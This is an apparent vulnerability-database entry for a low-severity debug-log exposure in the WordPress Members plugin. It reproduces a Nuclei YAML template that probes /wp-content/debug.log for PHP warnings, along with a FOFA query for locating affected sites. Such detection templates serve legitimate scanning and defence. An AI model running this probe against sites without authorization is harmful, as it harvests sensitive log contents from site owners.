---
title: 'wp-members-log-disclosure: WordPress Members Plugin - Debug/Error Log Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Members Plugin
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-members-log-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/WmecaVYMg_idfsbEVeLGGFgPSId3VE0ngRZXEzr_s8DyEsKFNuAPvHIkBz_zk6cbGvJJs2jwBIYOmZ2zwxjvUD3yDYd6nEyeHqWD9zCrSc0qbFYCo3eXAZJFdcP4
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-members-log-disclosure.yaml
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20492581905
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20492581906
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.7
- https://cve.imfht.com/poc_detail/7f7e1b7892bf2cdf3872fff5ca9756625dd2225f
- https://wordpress.org/plugins/members/
---

# wp-members-log-disclosure: WordPress Members Plugin - Debug/Error Log Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WmecaVYMg_idfsbEVeLGGFgPSId3VE0ngRZXEzr_s8DyEsKFNuAPvHIkBz_zk6cbGvJJs2jwBIYOmZ2zwxjvUD3yDYd6nEyeHqWD9zCrSc0qbFYCo3eXAZJFdcP4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Members Plugin
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

The WordPress Members plugin exposes error/debug log files that may contain sensitive information.

## PoC

```yaml
id: wp-members-log-disclosure

info:
  name: WordPress Members Plugin - Debug/Error Log Disclosure
  author: ritikchaddha
  severity: low
  description: |
    The WordPress Members plugin exposes error/debug log files that may contain sensitive information.
  reference:
    - https://wordpress.org/plugins/members/
    - https://pentest-tools.com/vulnerabilities-exploits/wordpress-members-membership-and-user-role-editor-plugin-error-log-disclosure_28354
  metadata:
    max-request: 1
    vendor: wordpress
    product: members
    framework: wordpress
    fofa-query: body="/wp-content/plugins/members"
  tags: wordpress,wp-plugin,members,exposure,logs,vuln

flow: http(1) && http(2)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    redirects: true
    matchers:
      - type: word
        part: body
        words:
          - "/members"
        internal: true

  - method: GET
    path:
      - "{{BaseURL}}/wp-content/debug.log"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'regex("[[0-9]{2}-[a-zA-Z]{3}-[0-9]{4} [0-9]{2}:[0-9]{2}:[0-9]{2} [A-Z]{3}] PHP", body)'
          - 'contains_any(body, "PHP Warning:", "PHP Notice:", "Undefined array", "Undefined variable")'
        condition: and
# digest: 4a0a00473045022100d2cf50e44bad0fdb5c42c56a3034ee7d6a60f0fa10d80ea1be4eaa2706820ceb022062561d39486bf5130c5328dda3526d3be0c2fb15058ea6b98f214fab481bdef0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-members-log-disclosure-wordpress-members-plugin-debug-error-log-disclosure.yaml`](../../pocs/2026/2026_wp-members-log-disclosure-wordpress-members-plugin-debug-error-log-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-members-log-disclosure.yaml
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20492581905
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20492581906
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.7
- https://cve.imfht.com/poc_detail/7f7e1b7892bf2cdf3872fff5ca9756625dd2225f
- https://wordpress.org/plugins/members/
